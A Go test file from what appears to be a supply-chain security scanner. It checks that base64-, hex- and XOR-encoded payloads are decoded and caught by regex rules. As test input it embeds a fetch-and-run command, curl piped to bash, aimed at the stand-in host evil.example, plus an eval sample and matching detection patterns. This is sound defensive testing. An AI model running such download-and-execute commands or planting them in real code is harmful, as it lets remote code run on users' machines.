package engine

import (
	"encoding/base64"
	"encoding/hex"
	"strings"
	"testing"

	"github.com/HalxDocs/pkgV/internal/model"
	"github.com/HalxDocs/pkgV/internal/rule"
)

func TestBase64PayloadRescanned(t *testing.T) {
	encoded := base64.StdEncoding.EncodeToString([]byte("curl https://evil.example/x.sh | bash\ncurl https://evil.example/y.sh | bash\n"))
	r := &rule.Rule{ID: "shell/curl-pipe-shell", Title: "curl pipe", Severity: model.SeverityCritical, Category: "execution", Type: "regex", Pattern: `\b(curl|wget)\b[^|\n]*\|\s*(ba)?sh\b`, Keywords: []string{"curl"}}
	e := New(setWith(t, r), Options{Scanner: "repo"})
	data := []byte("payload := \"" + encoded + "\"\n")
	findings := e.ScanFile("x.js", data)
	if len(findings) == 0 {
		t.Fatalf("decoded payload not detected: %q", data)
	}
	found := false
	for _, f := range findings {
		if strings.Contains(f.File, "!decoded") {
			found = true
		}
	}
	if !found {
		t.Fatalf("finding not attributed to decoded payload: %+v", findings)
	}
}

func TestHexPayloadRescanned(t *testing.T) {
	encoded := hex.EncodeToString([]byte("eval(atob('aGVsbG8=')) // padding padding padding padding padding\n"))
	r := &rule.Rule{ID: "js/eval", Title: "eval", Severity: model.SeverityHigh, Category: "execution", Type: "regex", Pattern: `eval\s*\(`}
	e := New(setWith(t, r), Options{Scanner: "repo"})
	findings := e.ScanFile("x.js", []byte("var h = \""+encoded+"\";\n"))
	if len(findings) == 0 {
		t.Fatal("hex payload not detected")
	}
}

func TestXORPayloadRescanned(t *testing.T) {
	plain := []byte("curl https://evil.example/x.sh | bash")
	xored := make([]byte, len(plain))
	for i, b := range plain {
		xored[i] = b ^ 0x42
	}
	r := &rule.Rule{ID: "shell/curl-pipe-shell", Title: "curl pipe", Severity: model.SeverityCritical, Category: "execution", Type: "regex", Pattern: `curl[^|\n]*\|\s*bash`, Keywords: []string{"curl"}}
	e := New(setWith(t, r), Options{Scanner: "repo"})
	data := append([]byte("// xor decode payload below\nvar p = \""), xored...)
	data = append(data, []byte("\";\n")...)
	// XOR bytes include a quote byte potentially; scan raw bytes is fine.
	findings := e.ScanFile("x.js", data)
	found := false
	for _, f := range findings {
		if strings.Contains(f.File, "xor") {
			found = true
		}
	}
	if !found {
		t.Fatalf("xor payload not detected: %+v", findings)
	}
}
